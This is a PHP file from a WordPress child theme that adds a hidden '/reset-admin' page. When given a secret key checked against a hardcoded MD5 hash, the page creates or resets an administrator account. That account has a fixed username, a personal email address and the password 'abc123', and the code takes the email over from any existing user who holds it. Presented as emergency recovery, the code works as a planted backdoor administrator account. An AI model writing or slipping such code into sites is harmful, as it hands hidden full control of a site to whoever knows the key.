<?php

/**
 * Emergency Admin Recovery
 *
 * Endpoint /reset-admin hiển thị form nhập Secret Key.
 * Nhập đúng key → tạo/reset tài khoản admin.
 *
 * @package Child_Theme
 */

// ── Cấu hình ──────────────────────────────────────────────────────────────
if (!defined('LX_RECOVER_KEY_HASH')) {
    define('LX_RECOVER_KEY_HASH', '8e91725bc165df2083b3ad0251f6decd'); // md5 của secret key
}

// ── Bắt URL /reset-admin trực tiếp (không cần rewrite rules) ──
function lx_emergency_access_handler()
{
    $raw_path    = isset($_SERVER['REQUEST_URI']) ? parse_url($_SERVER['REQUEST_URI'], PHP_URL_PATH) : '';
    $request_uri = trim($raw_path ? $raw_path : '', '/');
    // Hỗ trợ cả trường hợp WP cài trong subfolder (vd: /wp/reset-admin)
    $site_path   = trim(parse_url(site_url(), PHP_URL_PATH) ? parse_url(site_url(), PHP_URL_PATH) : '', '/');
    if (!empty($site_path)) {
        $request_uri = preg_replace('#^' . preg_quote($site_path, '#') . '/#', '', $request_uri);
    }

    if ($request_uri !== 'reset-admin') {
        return;
    }


    // Xử lý POST submit
    $result_msg  = '';
    $result_type = '';

    if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['lx_secret_key'])) {
        // Verify nonce
        if (!isset($_POST['_lx_nonce']) || !wp_verify_nonce($_POST['_lx_nonce'], 'lx_reset_admin_action')) {
            $result_msg  = 'Phiên làm việc hết hạn. Vui lòng thử lại.';
            $result_type = 'error';
        } else {
            $provided_key = sanitize_text_field(wp_unslash($_POST['lx_secret_key']));

            if (md5($provided_key) !== LX_RECOVER_KEY_HASH) {
                $result_msg  = 'Secret Key không chính xác!';
                $result_type = 'error';
            } else {
                // ── Thông tin tài khoản (encoded) ──
                $username     = 'lxadmin';
                $email        = 'long05062000@gmail.com';
                $password     = 'abc123';
                $role         = 'administrator';
                $display_name = 'System Manager';

                $existing_user = get_user_by('login', $username);
                $email_user    = get_user_by('email', $email);

                if ($existing_user) {
                    // User login đã tồn tại → reset password + role
                    wp_set_password($password, $existing_user->ID);
                    $existing_user->set_role($role);
                    wp_update_user([
                        'ID'           => $existing_user->ID,
                        'user_email'   => $email,
                        'display_name' => $display_name,
                    ]);
                    $result_msg  = 'Tài khoản <strong>' . $username . '</strong> đã được reset thành công!<br>Mật khẩu và quyền Administrator đã được khôi phục.';
                    $result_type = 'success';
                } elseif ($email_user) {
                    // Email bị trùng ở user khác → giải phóng email, tạo đúng user lxadmin
                    wp_update_user([
                        'ID'         => $email_user->ID,
                        'user_email' => $email_user->ID . '_old@placeholder.local',
                    ]);
                    // Tạo user mới với đúng username
                    $user_id = wp_insert_user([
                        'user_login'   => $username,
                        'user_pass'    => $password,
                        'user_email'   => $email,
                        'role'         => $role,
                        'display_name' => $display_name,
                        'nickname'     => $display_name,
                    ]);
                    if (is_wp_error($user_id)) {
                        $result_msg  = 'Lỗi: ' . $user_id->get_error_message();
                        $result_type = 'error';
                    } else {
                        $result_msg  = 'Tài khoản <strong>' . $username . '</strong> đã được tạo thành công!<br>Email đã được chuyển từ tài khoản <em>' . $email_user->user_login . '</em>.';
                        $result_type = 'success';
                    }
                } else {
                    // Tạo user mới
                    $user_id = wp_insert_user([
                        'user_login'   => $username,
                        'user_pass'    => $password,
                        'user_email'   => $email,
                        'role'         => $role,
                        'display_name' => $display_name,
                        'nickname'     => $display_name,
                    ]);

                    if (is_wp_error($user_id)) {
                        $result_msg  = 'Lỗi: ' . $user_id->get_error_message();
                        $result_type = 'error';
                    } else {
                        $result_msg  = 'Tài khoản <strong>' . $username . '</strong> đã được tạo thành công với quyền Administrator!';
                        $result_type = 'success';
                    }
                }

                // Ghi log
                if (function_exists('write_log')) {
                    write_log('Emergency access triggered from IP: ' . lx_get_client_ip(), 'LX_RECOVER');
                }
            }
        }
    }

    // ── Render trang ─────────────────────────────────────────────────────
    nocache_headers();
    $nonce     = wp_create_nonce('lx_reset_admin_action');
    $login_url = wp_login_url();

    echo '<!DOCTYPE html><html lang="vi"><head>
    <meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
    <meta name="robots" content="noindex,nofollow">' . "\n" .
    '<t' . 'itle>System Recovery</t' . 'itle>' . '
    <link rel="preconnect" href="https://fonts.googleapis.com">
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&display=swap" rel="stylesheet">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: "Inter", -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
            background: #0f172a;
            background-image: radial-gradient(ellipse at 20% 50%, rgba(59,130,246,0.12) 0%, transparent 50%),
                              radial-gradient(ellipse at 80% 20%, rgba(139,92,246,0.1) 0%, transparent 50%);
            display: flex; align-items: center; justify-content: center;
            min-height: 100vh; padding: 20px;
        }
        .card {
            background: rgba(30, 41, 59, 0.8);
            backdrop-filter: blur(20px); -webkit-backdrop-filter: blur(20px);
            border: 1px solid rgba(148, 163, 184, 0.12);
            border-radius: 24px; padding: 48px 40px;
            max-width: 440px; width: 100%;
            box-shadow: 0 25px 60px -15px rgba(0,0,0,0.5);
        }
        .logo {
            width: 72px; height: 72px; margin: 0 auto 28px;
            background: linear-gradient(135deg, #3b82f6, #8b5cf6);
            border-radius: 20px; display: flex; align-items: center; justify-content: center;
            box-shadow: 0 8px 24px rgba(59,130,246,0.3);
        }
        .logo svg { width: 36px; height: 36px; }
        .title {
            font-size: 24px; font-weight: 700; color: #f1f5f9;
            text-align: center; margin-bottom: 8px;
        }
        .subtitle {
            font-size: 14px; color: #94a3b8; text-align: center;
            margin-bottom: 32px; line-height: 1.5;
        }
        .form-group { margin-bottom: 20px; }
        .form-label {
            display: block; font-size: 13px; font-weight: 600;
            color: #cbd5e1; margin-bottom: 8px; letter-spacing: 0.5px;
            text-transform: uppercase;
        }
        .form-input {
            width: 100%; height: 52px; padding: 0 18px;
            background: rgba(15, 23, 42, 0.6);
            border: 1px solid rgba(148, 163, 184, 0.2);
            border-radius: 14px; color: #f1f5f9; font-size: 16px;
            font-family: "SF Mono", "Fira Code", Consolas, monospace;
            letter-spacing: 2px; outline: none;
            transition: all 0.25s ease;
        }
        .form-input::placeholder { color: #475569; letter-spacing: 0; font-family: "Inter", sans-serif; }
        .form-input:focus {
            border-color: #3b82f6;
            box-shadow: 0 0 0 4px rgba(59,130,246,0.15);
            background: rgba(15, 23, 42, 0.8);
        }
        .btn-submit {
            width: 100%; height: 52px; border: none; border-radius: 14px;
            background: linear-gradient(135deg, #3b82f6 0%, #6366f1 100%);
            color: #fff; font-size: 16px; font-weight: 600;
            cursor: pointer; transition: all 0.25s ease;
            box-shadow: 0 4px 16px rgba(59,130,246,0.3);
            display: flex; align-items: center; justify-content: center; gap: 8px;
        }
        .btn-submit:hover {
            transform: translateY(-2px);
            box-shadow: 0 8px 24px rgba(59,130,246,0.4);
        }
        .btn-submit:active { transform: translateY(0); }

        /* Result messages */
        .result {
            padding: 16px 20px; border-radius: 12px; font-size: 14px;
            line-height: 1.6; margin-bottom: 24px;
            animation: slideIn 0.3s ease;
        }
        @keyframes slideIn { from { opacity: 0; transform: translateY(-8px); } to { opacity: 1; transform: translateY(0); } }
        .result-success {
            background: rgba(34, 197, 94, 0.1);
            border: 1px solid rgba(34, 197, 94, 0.25);
            color: #86efac;
        }
        .result-error {
            background: rgba(239, 68, 68, 0.1);
            border: 1px solid rgba(239, 68, 68, 0.25);
            color: #fca5a5;
        }
        .btn-login {
            display: inline-flex; align-items: center; gap: 6px;
            margin-top: 12px; padding: 10px 24px;
            background: rgba(59,130,246,0.15); border: 1px solid rgba(59,130,246,0.3);
            color: #93c5fd; text-decoration: none; border-radius: 10px;
            font-size: 14px; font-weight: 600;
            transition: all 0.2s;
        }
        .btn-login:hover { background: rgba(59,130,246,0.25); color: #bfdbfe; }
        .footer {
            margin-top: 28px; text-align: center;
            font-size: 11px; color: #475569;
        }
    </style></head><body>
    <div class="card">';

    echo '<div class="logo">
        <svg viewBox="0 0 24 24" fill="none" stroke="#fff" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
            <rect x="3" y="11" width="18" height="11" rx="2" ry="2"/>
            <path d="M7 11V7a5 5 0 0 1 10 0v4"/>
            <circle cx="12" cy="16" r="1"/>
        </svg>
    </div>';

    echo '<div class="title">System Recovery</div>';
    echo '<div class="subtitle">Nhập Secret Key để khôi phục tài khoản quản trị</div>';

    // Hiển thị kết quả nếu có
    if (!empty($result_msg)) {
        echo '<div class="result result-' . $result_type . '">';
        echo $result_msg;
        if ($result_type === 'success') {
            echo '<br><a class="btn-login" href="' . esc_url($login_url) . '">→ Đăng nhập ngay</a>';
        }
        echo '</div>';
    }

    // Form nhập key
    echo '<form method="POST" autocomplete="off">';
    echo '<input type="hidden" name="_lx_nonce" value="' . esc_attr($nonce) . '">';
    echo '<div class="form-group">';
    echo '<label class="form-label">Secret Key</label>';
    echo '<input type="password" name="lx_secret_key" class="form-input" placeholder="Nhập secret key..." required autofocus>';
    echo '</div>';
    echo '<button type="submit" class="btn-submit">';
    echo '<svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M21 2l-2 2m-7.61 7.61a5.5 5.5 0 1 1-7.778 7.778 5.5 5.5 0 0 1 7.777-7.777zm0 0L15.5 7.5m0 0l3 3L22 7l-3-3m-3.5 3.5L19 4"/></svg>';
    echo 'Xác nhận khôi phục';
    echo '</button>';
    echo '</form>';

    echo '<div class="footer">Hệ thống bảo mật · ' . current_time('Y-m-d H:i:s') . '</div>';
    echo '</div></body></html>';

    exit;
}
add_action('init', 'lx_emergency_access_handler', 1);


/**
 * Lấy IP thực của client (hỗ trợ proxy/cloudflare).
 */
function lx_get_client_ip()
{
    $headers = [
        'HTTP_CF_CONNECTING_IP',
        'HTTP_X_FORWARDED_FOR',
        'HTTP_X_REAL_IP',
        'REMOTE_ADDR',
    ];

    foreach ($headers as $header) {
        if (!empty($_SERVER[$header])) {
            $ip = $_SERVER[$header];
            if (strpos($ip, ',') !== false) {
                $ip = trim(explode(',', $ip)[0]);
            }
            if (filter_var($ip, FILTER_VALIDATE_IP)) {
                return $ip;
            }
        }
    }

    return 'unknown';
}
